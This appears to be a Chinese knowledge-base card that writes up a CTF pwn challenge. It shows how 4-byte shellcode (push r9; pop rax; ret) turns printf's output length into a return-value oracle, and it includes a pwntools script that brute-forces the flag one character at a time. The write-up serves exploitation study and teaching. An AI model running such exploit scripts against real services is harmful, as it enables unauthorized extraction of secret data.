---
id: ctf-pwn-4byte-shellcode-push-r9-pop-rax-printf-length-oracle
title: 4 字节 shellcode oracle 爆破 flag：push r9; pop rax; ret 把 printf 的返回长度写入 rax（v5 返回值校验），用 name padding 长度逐字符碰撞出 flag[index]
type: scenario
domain: ctf
path: ctf/pwn
technique: 4byte-shellcode-rax-oracle-printf-length-brute
tags:
- ctf
- pwn
- shellcode-length-limit
- rax-oracle
- printf-return-value
- bruteforce
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T11:00:34+08:00'
  notes: 已对照原文核对；codepwn 思路（4 字节 shellcode push r9;pop rax;ret = AQX\xC3、printf 长度 22+i、chr(i+0x16) 逐字符 oracle、index 0..31）与原文 PoC 一致；注意卡片知识库 id 已为 ctf-pwn-4byte-shellcode-push-r9-pop-rax-printf-length-oracle（与 staging cards.json 中带题名的旧 id 不同，按实际存在的卡核对）；dedup 与 ctf-pwn-three-byte-shellcode-compare-oracle-bruteforce(0.9176) 差异理由成立；非组件类无版本字段。
url: /docs/ctf/pwn/ctf-pwn-4byte-shellcode-push-r9-pop-rax-printf-length-oracle/
draft: false
kb_aliases:
- codepwn
- push r9 pop rax ret
- 4 字节 shellcode
- 返回值 oracle 爆破
- printf 返回字节数利用
- 逐字符爆破 flag
---

## 一句话结论

题目允许提交至多 4 字节的 shellcode 并 `call` 它，把返回值（v5/rax）与 flag 某下标的字符比较、相等则打印 `bye!`。4 字节里用 `push r9; pop rax; ret`（`\x41\x51\x58\xC3`）把 printf 输出字节数（在 r9 里）搬进 rax 当返回值；再通过控制 name 的 padding 长度让 printf 恰好输出 22+i 字节，逐字符碰撞 `flag[index] = chr(i+0x16)`，按 index 0..31 爆破出整个 flag。

## 原理

- **校验模型**：程序先存 flag 到内存，让攻击者选择下标 index；随后 `call` 攻击者提交的（≤4 字节）shellcode，取返回值 v5 与 `flag[index]` 比较，相等打印 `bye!`（或类似可观测信号）。
- **4 字节内改 rax**：shellcode 只能 4 字节，无法直接 mov 立即数；但 x86-64 里 `push r9; pop rax; ret`（41 51 / 58 / C3）共 4 字节，可把调用时 r9 的值送进 rax 作返回值。
- **r9 = printf 输出字节数**：调用 shellcode 前程序 printf 了 `"Hello are you ready? " + name`，相关寄存器（r9）保存本次 printf 写出的字符数；name 的 padding 长度 i 可控，因此返回的 rax = 22 + i（22 即 `"Hello are you ready? "` 长度 0x16）。
- **逐字符 oracle**：对每个 index，枚举 i∈[1,0x7e] 发送 padding='a'×i，若响应出现 `bye!` 则 `flag[index] = chr(i + 0x16)`；32 个 index 跑完即 flag。

## 触发条件

- 程序允许用户提交不超过 4 字节可执行代码并 call，返回值参与对 flag 字符的比较。
- 调用前有 printf 且其返回/相关寄存器可被读（r9 保存输出长度）。
- 有可观测的成功信号（如打印 bye!）。

## 利用步骤

1. 逆向后确认：flag[index] 与 shellcode 返回值比较、shellcode≤4 字节、调用前 printf 打印含可控长度 name。
2. 提交 shellcode `\x41\x51\x58\xC3`（push r9; pop rax; ret）。
3. 对 index 0..31、i 1..0x7e：发送 `name(0x100, 'a'*i)`，读响应，含 `bye!` 则记 `chr(i+0x16)`。
4. 拼出 32 字符 flag。

## PoC

```python
from pwn import *
context.log_level = 'CRITICAL'

def attempt(index, i):
    sh = remote(HOST, PORT)
    sh.recvuntil('this is my gift for you, take it!\n')
    sh.sendline(str(index))                 # 选择 flag 下标
    sh.recvuntil('input your code:\n')
    sh.send(b'AQX\xC3')                     # push r9; pop rax; ret
    sh.recvuntil('tell me your name size:\n'); sh.sendline('256')
    sh.recvuntil('input your name:\n'); sh.sendline('a' * i)   # padding 长度 = i
    sh.recvuntil('Hello are you ready? ' + 'a' * i + '\n'); sh.sendline()
    ok = b'bye!' in sh.recv()
    sh.close()
    return ok

flag = ''
for index in range(32):
    for i in range(1, 0x7f):
        if attempt(index, i):
            flag += chr(i + 0x16)           # 0x16 = len("Hello are you ready? ")
            break
print(flag)
```

## 变体与关联

- 变体：rax 也可用 `xchg eax, r9` 等短指令获得；同理可用其它“已知长度的输出/返回值”当 oracle（puts 返回长度、read 返回值）。
- 关联：[[ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop]] 等 CTF 逐字符 oracle 类题；[[ctf-pwn-blind-format-string-dump-binary-got-hijack]]（利用输出内容 oracle 的盲打思路）。
- 边界：r9 未必总是 printf 长度（依赖编译器代码生成/glibc 版本），需按实际汇编确认寄存器；比较若是 int 截断也要对齐符号。

## 检测与防御

- （CTF 型）看到「shellcode 长度受限 + 返回值比较」：找短指令把已知寄存器（长度/返回值）搬进 rax 做 oracle。
- 防御视角：不要让用户代码返回值直接参与敏感比较；限制 shellcode 长度同时做沙箱；比较使用不可观测的常量时间路径。
